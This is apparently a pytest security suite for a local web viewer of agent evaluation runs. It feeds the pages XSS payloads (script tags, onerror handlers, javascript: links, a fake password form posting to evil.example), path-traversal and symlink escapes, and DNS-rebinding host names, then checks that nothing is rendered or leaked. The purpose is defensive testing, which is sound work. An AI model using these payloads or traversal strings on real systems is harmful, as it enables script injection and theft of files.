"""web-read: attacks, and what holds for every page. Hooks and addresses: test_web_pages.py.

Everything from a folder or a run is hostile here. The markup in it carries `data-evil`, so an element with that
attribute proves that text became markup. Pages for "every page" are found by following the links.

`site.raw_get` sends a path exactly as written, because HTTP clients tidy up `..` before they send it.
"""

import json
import re
import sqlite3
import sys
import time
from urllib.parse import quote, urljoin, urlsplit

import pytest
from grading_kit import CAUSE, QUEUED, RUNNING, USED, failed, infra, passed, tried
from run_dirs import answering, call, subagent, xlsx
from sample_folder import MODEL
from web_kit import (
    FOLDER,
    HOME,
    OPUS,
    Page,
    invented,
    quoted,
    says,
    scored,
    story,
    story_failed,
    story_passed,
    words,
)

from evalcore import reviews

LEAK = "outside-the-folder-4711"
EVIL = "\"'><script data-evil>evil()</script><img data-evil src=x onerror=evil()>"
SHOWN = "<script data-evil>evil()</script>"  # what a person reads when it is escaped
MODEL_SCREEN = f"{FOLDER}/tests/{{}}?model={MODEL}&version={{}}&try=1"

started = []
watching = False
STARTS = ("subprocess.Popen", "os.posix_spawn", "os.fork", "os.forkpty", "os.exec", "os.spawn", "os.system",
          "pty.spawn")  # fmt: skip


def note_starts(event, args):
    if watching and event in STARTS:
        started.append((event, args[:1]))


sys.addaudithook(note_starts)


@pytest.fixture
def full_site(site, grader_versions):
    """Something on every page, also what is unusual."""
    story(site)
    site.edit_folder({"hooks/hooks.json": "{}", "docs/guide.md": "# Guide\n\nRead [this](../assets/policy.txt).\n"},
                     note="Add a guide")  # fmt: skip
    case_id = site.store.one("SELECT id FROM cases")["id"]
    other, waiting = site.lab.case("closed", title="Closed order"), site.lab.case("limits", title="Two limits")
    site.lab.sample.add_case("draft", approved=False)
    batch = site.batch(
        {case_id: [story_passed(), story_failed()], other: [failed(), infra()], waiting: [RUNNING, QUEUED]}
    )
    for run_id in site.run_ids(batch, case_id):
        site.log(run_id, answering(call("Read", file_path="a.txt"), "Text"), work={"b.xlsx": xlsx({"S": [["a", 1]]})})
    site.batch({case_id: [story_passed(cost_usd=None)] * 2}, model=OPUS)
    grade = site.grade(site.hand_run("Reconcile the week", known_version=False), CAUSE, "passed", "Named.")
    reviews.review(site.store, grade, False, "It doesn't.")
    site.hand_run("Reconcile the month", work={"out/report.md": "# Report\n", "out/b.xlsx": xlsx({"S": [["a", 1]]})})
    scored(site.store, {"version": "v1", "set": "held_out", "at": "2026-12-22T10:00:00", "agreement": 0.9,
                        "false_pass_rate": 0.05, "consistency": 1.0, "quotes_verified": 1.0})  # fmt: skip
    return site


@pytest.fixture
def evil_site(site, grader_versions):
    """Markup in every place that a folder, a test, a run, a grade or a person can fill."""
    store, lab = site.store, site.lab
    config = json.loads(store.one("SELECT config_json FROM folders")["config_json"])
    config["stages"][0]["title"] = f"Pull {EVIL}"
    config["tools"]["internal-gl"]["get_balances"]["description"] = EVIL
    site.set("folders", "gl-reconciler", name=f"Ledger {EVIL}", description=EVIL, config_json=json.dumps(config))
    site.edit_folder(
        {
            "skills/gl-recon/SKILL.md": f"---\nname: gl-recon\ndescription: |\n  {EVIL}\nx{EVIL[2:]}: y\n---\n{EVIL}\n",
            "agents/checker.md": f"---\nname: \"{EVIL[2:]}\"\ndescription: d\n---\n{EVIL}\n",
            "assets/code.py": EVIL, "assets/page.html": f"<html><body>{EVIL}</body></html>",
            "assets/drawing.svg": f"<svg xmlns='http://www.w3.org/2000/svg' data-evil onload='evil()'>{EVIL}</svg>",
            "assets/<img data-evil src=x onerror=evil()>.txt": "A name like markup",
            "assets/policy.txt": f"Tolerance {EVIL}\n",
        },
        note=EVIL,
    )  # fmt: skip
    (lab.sample.source.parent / "SOURCE.md").write_text(
        f"# Source\n\n- Repo: javascript:evil()//{EVIL}\n- License: {EVIL}\n"
    )

    criterion = {**CAUSE, "text": f"Cause {EVIL}", "instructions": EVIL}
    changes = {"title": f"Evil {EVIL}", "prompt": EVIL, "expected": EVIL,
               "tools": {"internal-gl": {"tables": {"balances": [{"account": EVIL}]}}}}  # fmt: skip
    case_id = lab.case("evil", (USED, criterion), **changes)
    outcome = {"final_text": EVIL, "error": f"Broke {EVIL}"}
    for version in (1, 2):
        batch = site.batch({case_id: [tried("error", **outcome)]}, version=version)
        [run_id] = site.run_ids(batch, case_id)
        site.log(
            run_id, answering(call(f"mcp__internal-gl__{EVIL}", **{EVIL: EVIL}), EVIL),
            answering(call("mcp__internal-gl__get_balances", account=EVIL), EVIL),
            subagent(EVIL, answering(call("Bash", command=EVIL, description=EVIL), EVIL)),
            answering(call("Write", file_path="report.md", content=EVIL), EVIL),
            prompt=EVIL, final=EVIL, work={"report.md": EVIL, "<img data-evil src=x>.html": EVIL}, left_out=[EVIL],
        )  # fmt: skip
        site.grade(run_id, USED, "passed", EVIL, {"quote": EVIL, "where": EVIL})
        grade = site.grade(run_id, criterion, "failed", f"Reason {EVIL}", quoted(EVIL, EVIL, EVIL), invented(EVIL),
                           left_out=[EVIL])  # fmt: skip
        site.explain(run_id, context=EVIL, task=EVIL, action=EVIL, result=EVIL)
    reviews.review(store, grade, False, EVIL)
    hand_run = site.hand_run(f"By hand {EVIL}", answering(call("Bash", command=EVIL), EVIL), final=EVIL,
                             left_out=[{"path": EVIL, "reason": EVIL}], work={"out.html": EVIL})  # fmt: skip
    site.set("runs", hand_run, model=EVIL)
    return site


def pages_of(found):
    return {address: Page(r) for address, r in found.items() if r.headers["content-type"].startswith("text/html")}


# --- text that would like to be markup ----------------------------------------------------


def check_markup(address, page):
    """Nothing on this page came from the attack, runs a script or loads something from elsewhere."""
    for element in page.all():
        where = f"<{element.tag} {element.attrs}> on {address}"
        assert "data-evil" not in element.attrs, f"text became markup: {where}"
        assert not [name for name in element.attrs if name.startswith("on")], f"a script in an attribute: {where}"
        if element.tag == "script":
            inline = "".join(child for child in element.children if isinstance(child, str)).strip()
            assert element.attrs.get("src") and not inline, f"an inline script: {where}"
        for name in ("href", "src", "action", "formaction", "data", "poster", "srcset", "background", "xlink:href"):
            value = re.sub(r"[\x00-\x20]", "", element.attrs.get(name, "")).lower()
            assert not value.startswith(("javascript:", "vbscript:", "data:text")), f"a script in a link: {where}"
            if name != "href" or element.tag == "link":
                assert urlsplit(urljoin(HOME, value)).netloc == urlsplit(HOME).netloc, f"loads from elsewhere: {where}"
        assert "evil.example" not in element.attrs.get("style", ""), f"loads from elsewhere: {where}"


def test_markup_from_folders_and_runs_stays_text_on_every_page(evil_site):
    found = evil_site.crawl()
    pages = pages_of(found)

    for kind in ("/files/", "/tests/", "/runs/", "/history", "/compare", "/grader", "/files/assets/page.html"):
        assert any(kind in address for address in pages), f"no link led to {kind}"
    for address, page in pages.items():
        check_markup(address, page)
    for address, response in found.items():
        if address not in pages:  # such as a raw log: a browser must not take it for a page
            assert response.headers["content-type"].startswith(("text/plain", "application/")), address
            assert "xml" not in response.headers["content-type"], address
            assert response.headers.get("x-content-type-options") == "nosniff", address


def test_escaped_text_can_still_be_read(evil_site):
    run_id = evil_site.store.one("SELECT id FROM runs WHERE kind = 'test' ORDER BY rowid DESC")["id"]
    places = {
        "/": "Ledger", f"{FOLDER}/tests": "Evil", f"{FOLDER}/runs": "By hand", f"/runs/{run_id}": "Reason",
        MODEL_SCREEN.format("evil", 2): "Reason", "/grader": "Cause",
    }  # fmt: skip

    for address, before in places.items():
        says(evil_site.get(address), re.compile(rf"{before} \"'>{re.escape(SHOWN)}"))
    says(evil_site.get(f"{FOLDER}/files/assets/code.py").hook("file"), SHOWN)


def test_a_file_with_markup_in_its_name_can_be_opened(evil_site):
    page = evil_site.get(f"{FOLDER}/files")

    says(evil_site.follow(page, "<img data-evil").hook("file"), "A name like markup")


HOSTILE_MARKDOWN = """# Guide

[one](javascript:evil()) [two](JaVaScRiPt:evil()) [three](&#106;avascript:evil()) [four](data:text/html,<b>x</b>)
[five](vbscript:evil()) <javascript:evil()> [six][ref]

![pixel](https://evil.example/pixel.png) ![pixel](//evil.example/pixel.png)

<script data-evil>evil()</script>
<img data-evil src="https://evil.example/a.png" onerror="evil()">
<iframe data-evil src="https://evil.example"></iframe>
<form data-evil action="https://evil.example"><input name="password"><button>Log in</button></form>
<style>@import url(https://evil.example/a.css); body { display: none }</style>
<div style="position:fixed;inset:0;background:url(https://evil.example/b.png)">cover</div>
<svg data-evil onload="evil()"><a xlink:href="javascript:evil()">x</a></svg>
<meta http-equiv="refresh" content="0;url=https://evil.example">
<base href="https://evil.example/">
<link rel="stylesheet" href="https://evil.example/c.css">

[fine](https://example.com/docs)

[ref]: javascript:evil()
"""


def test_markdown_is_cleaned(site):
    site.edit_folder({"docs/guide.md": HOSTILE_MARKDOWN})
    address = f"{FOLDER}/files/docs/guide.md"
    plain = site.get(f"{FOLDER}/files/assets/policy.txt")

    page = site.get(address)
    file = page.hook("file")

    check_markup(address, page)
    assert "Guide" in [heading.text for heading in file.tags("h1")]  # it is still rendered
    assert file.link("fine") == "https://example.com/docs"
    assert not file.tags("iframe", "form", "input", "button", "style", "svg", "object", "embed", "meta", "base", "link")
    assert not [img for img in file.tags("img") if "evil.example" in img.attrs.get("src", "")]
    assert not [element for element in file.all() if "position" in element.attrs.get("style", "")]
    assert len(page.tags("base", "meta", "style")) == len(plain.tags("base", "meta", "style"))


def test_an_unknown_name_is_not_echoed_as_markup(site):
    for path in (f"/folders/{quote(EVIL, safe='')}", f"/runs/{quote(EVIL, safe='')}",
                 f"{FOLDER}/files/{quote(EVIL, safe='')}", f"{FOLDER}/tests/{quote(EVIL, safe='')}",
                 f"{FOLDER}/runs?show={quote(EVIL, safe='')}",
                 f"{FOLDER}/tests?version={quote(EVIL, safe='')}",
                 f"{FOLDER}/compare?base=1&new=1&model={quote(EVIL, safe='')}",
                 f"{FOLDER}/files?version={quote(EVIL, safe='')}"):  # fmt: skip
        response = site.client.get(path)
        assert response.status_code < 500
        check_markup(path, Page(response))


# --- headers ------------------------------------------------------------------------------


def policy_of(response):
    header = response.headers.get("content-security-policy", "")
    parts = (part.split() for part in header.split(";") if part.strip())
    return {name.lower(): sources for name, *sources in parts}


@pytest.mark.parametrize("address, status", [
    ("/", 200), (FOLDER, 200), (f"{FOLDER}/files/skills/gl-recon/SKILL.md", 200), ("/grader", 200), ("/nothing", 404),
])  # fmt: skip
def test_the_content_security_policy_allows_only_our_own_files(site, address, status):
    response = site.client.get(address)
    policy = policy_of(response)

    assert response.status_code == status
    assert policy.get("default-src") in (["'self'"], ["'none'"]), policy
    scripts = policy.get("script-src", policy["default-src"])
    assert scripts in (["'self'"], ["'none'"]), f"no inline script, no eval, no other site: {scripts}"
    for name, sources in policy.items():
        allowed = {"'self'", "'none'", *({"data:"} if name == "img-src" else ())}
        allowed |= {"'unsafe-inline'"} if name.startswith("style-src") else set()
        assert set(sources) <= allowed, f"{name} allows {sources}"
    for name in ("base-uri", "form-action", "frame-ancestors"):  # these don't fall back to default-src
        assert name in policy, f"{name} is open"
    assert response.headers.get("x-content-type-options") == "nosniff"


def test_what_the_pages_load_comes_with_the_app(full_site):
    page = full_site.get(MODEL_SCREEN.format("november", 1))
    files = [e.attrs.get("src") or e.attrs.get("href") for e in page.tags("script", "link", "img")]

    for file in filter(None, files):
        response = full_site.client.get(urljoin(page.address, file))
        assert response.status_code == 200, file
        kind = response.headers["content-type"]
        assert not kind.startswith("text/html"), f"{file} is {kind}"


@pytest.mark.parametrize("host", [
    "evil.example", "evil.example:8300", "localhost.evil.example", "127.0.0.1.evil.example:8300",
    "evil.example#127.0.0.1", "127.0.0.1@evil.example", "0.0.0.0:8300", "",
])  # fmt: skip
def test_another_host_name_gets_nothing(site, host):
    """A website can point its own name at 127.0.0.1 and would then read the pages (DNS rebinding)."""
    for path in ("/", FOLDER, "/runs/nothing"):
        status, body = site.raw_get(path, host)
        assert 400 <= status < 500, f"{path} for {host!r} gave {status}"
        assert "Reconcile the ledger" not in body


@pytest.mark.parametrize("host", ["127.0.0.1:8300", "localhost:8300", "127.0.0.1", "localhost", "localhost:9000"])
def test_this_computer_is_let_in(site, host):
    assert site.raw_get("/", host)[0] == 200


# --- paths that leave the folder ----------------------------------------------------------


@pytest.fixture
def outside(site):
    """A file in the data directory, and links to it that were planted in the stored version and in a run."""
    secret = site.store.path("secret.txt")
    secret.write_text(LEAK)
    (site.version_dir() / "assets" / "link.txt").symlink_to(secret)
    (site.version_dir() / "assets" / "linked").symlink_to(site.store.dir)
    return secret


@pytest.mark.parametrize("path", [
    "../../secret.txt", "assets/../../../secret.txt", "..%2f..%2fsecret.txt", "%2e%2e/%2e%2e/secret.txt",
    "%2e%2e%2f%2e%2e%2fsecret.txt", "..%252f..%252fsecret.txt", "..%5c..%5csecret.txt", "./../../secret.txt",
    "assets/link.txt", "assets/linked/secret.txt", "{absolute}", "%2F{absolute}", "/{absolute}",
    "../../secret.txt%00.md", "../../evalcore.db", "assets", "assets/", "%00", "a" * 5000,
])  # fmt: skip
@pytest.mark.parametrize("query", ["", "?version=1"])
def test_no_path_leads_out_of_the_folder(site, outside, path, query):
    status, body = site.raw_get(f"{FOLDER}/files/{path.replace('{absolute}', str(outside))}{query}")

    assert LEAK not in body and "SQLite format" not in body
    assert status < 500
    if path not in ("assets", "assets/"):
        assert status in (400, 404)


@pytest.mark.parametrize("path", [
    "/folders/..%2f..%2fsecret.txt", "/runs/..%2fsecret.txt", "/runs/..", "/folders/%2e%2e/files/secret.txt",
    f"{FOLDER}/tests/..%2f..%2fsecret.txt", "/static/../../../../../../../../../../../../etc/hosts",
    "/static/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fhosts", "/static/%2fetc%2fhosts",
])  # fmt: skip
def test_no_other_address_reads_a_file_from_elsewhere(site, outside, path):
    status, body = site.raw_get(path)

    assert 400 <= status < 500
    assert LEAK not in body and "broadcasthost" not in body


def test_a_link_among_the_files_of_a_run_is_not_followed(site, outside):
    run_id = site.hand_run("Reconcile the week", work={"report.md": "Fine\n"})
    (site.store.path("runs", run_id) / "after" / "leak.txt").symlink_to(outside)

    found = site.crawl(f"/runs/{run_id}")

    assert not [address for address, response in found.items() if LEAK in response.text]


# --- what holds for every page ------------------------------------------------------------


def test_every_link_leads_somewhere_and_every_page_reads_well(full_site):
    pages = pages_of(full_site.crawl())
    ids = [run["id"] for run in full_site.store.all("SELECT id FROM runs")]
    singular = words(r"(?<![.\d$])\b1 (tries|tests|runs|files|steps|grades|skills|agents|drafts|versions)\b")
    fields = words(r"\b(not_run|infra_error|not_graded|not_checked|still_fails|not_comparable|case_id|too_large)\b")

    kinds = ("/files/", "/tests/", "/runs/", "/history", "/compare", "/grader", "show=hand", "try=2", OPUS)
    for kind in kinds:
        assert any(kind in address for address in pages), f"no link led to {kind}"
    for address, page in pages.items():
        titles = page.tags("title")
        assert titles and "".join(titles[0].children).strip(), f"{address} has no title"
        assert page.tags("h1"), f"{address} has no heading"
        for line in page.lines:
            assert not singular.search(line), f"{address}: {line}"
            assert line not in ("None", "null", "nan"), f"{address}: {line}"
        if "/files/" in address:
            continue  # what a file says is not ours
        assert not fields.search(page.open_text), f"{address}: {fields.search(page.open_text)[0]}"
        assert not [run_id for run_id in ids if run_id in page.open_text], f"{address} shows an id"


def test_opening_pages_starts_nothing_and_changes_nothing(full_site, ai, monkeypatch):
    global watching

    def everything():
        tables = [row["name"] for row in full_site.store.all("SELECT name FROM sqlite_master WHERE type = 'table'")]
        return {table: full_site.store.all(f"SELECT * FROM {table}") for table in tables}

    full_site.get("/")  # so that the app itself is loaded
    before = everything()
    started.clear()
    watching = True
    try:
        pages = full_site.crawl()
    finally:
        watching = False

    assert len(pages) > 15
    assert not started, f"opening a page started a program: {started}"
    assert not ai.calls and not full_site.lab.sample.calls()
    assert everything() == before


def test_pages_can_be_read_while_another_process_writes(full_site):
    """A running batch holds the database's write lock again and again."""
    addresses = ["/", FOLDER, f"{FOLDER}/tests", f"{FOLDER}/runs", f"{FOLDER}/history", "/grader",
                 MODEL_SCREEN.format("november", 1)]  # fmt: skip
    writer = sqlite3.connect(full_site.store.dir / "evalcore.db", isolation_level=None)
    writer.execute("BEGIN IMMEDIATE")
    writer.execute("UPDATE folders SET name = 'Half written'")
    try:
        started_at = time.monotonic()
        for address in addresses:
            assert "Half written" not in full_site.get(address).text
        assert time.monotonic() - started_at < 15
    finally:
        writer.execute("ROLLBACK")
        writer.close()


# --- size ---------------------------------------------------------------------------------

GENEROUS_S = 10  # the limit is there for a page that takes minutes, not to measure speed


def seconds_for(site, address):
    begun = time.monotonic()
    page = site.get(address)
    return time.monotonic() - begun, page


def test_pages_with_200_tests_answer_in_time(site):
    with site.store.transaction():
        ids = [site.lab.case(f"t{number}", title=f"Test number {number:03}") for number in range(200)]
        site.batch({case_id: [passed(), failed() if n % 4 == 0 else passed()] for n, case_id in enumerate(ids)})
    site.edit_folder({"assets/policy.txt": "Tolerance: 0.75\n"})

    for address in ("/", FOLDER, f"{FOLDER}/tests", f"{FOLDER}/runs", f"{FOLDER}/history", "/grader",
                    f"{FOLDER}/compare?base=1&new=2&model={MODEL}"):  # fmt: skip
        seconds, page = seconds_for(site, address)
        assert seconds < GENEROUS_S, f"{address} took {seconds:.0f} s"
        if address.endswith("/tests"):
            says(page, "150 of 200 passed")
            assert len(page.hooks("test")) == 200


def test_a_run_with_500_steps_answers_in_time(site):
    case_id = site.lab.case("long", (USED,))
    [run_id] = site.run_ids(site.batch({case_id: [tried()]}), case_id)
    calls = [answering(call("Read", file_path=f"file{n}.txt"), f"line {n}\n" * 300) for n in range(500)]
    site.log(run_id, *calls)

    for address in (f"/runs/{run_id}", MODEL_SCREEN.format("long", 1)):
        seconds, page = seconds_for(site, address)
        assert seconds < GENEROUS_S, f"{address} took {seconds:.0f} s"
        steps = page.hooks("step")
        assert len(steps) == 502  # with the prompt and the answer
        says(steps[500], "line 499")
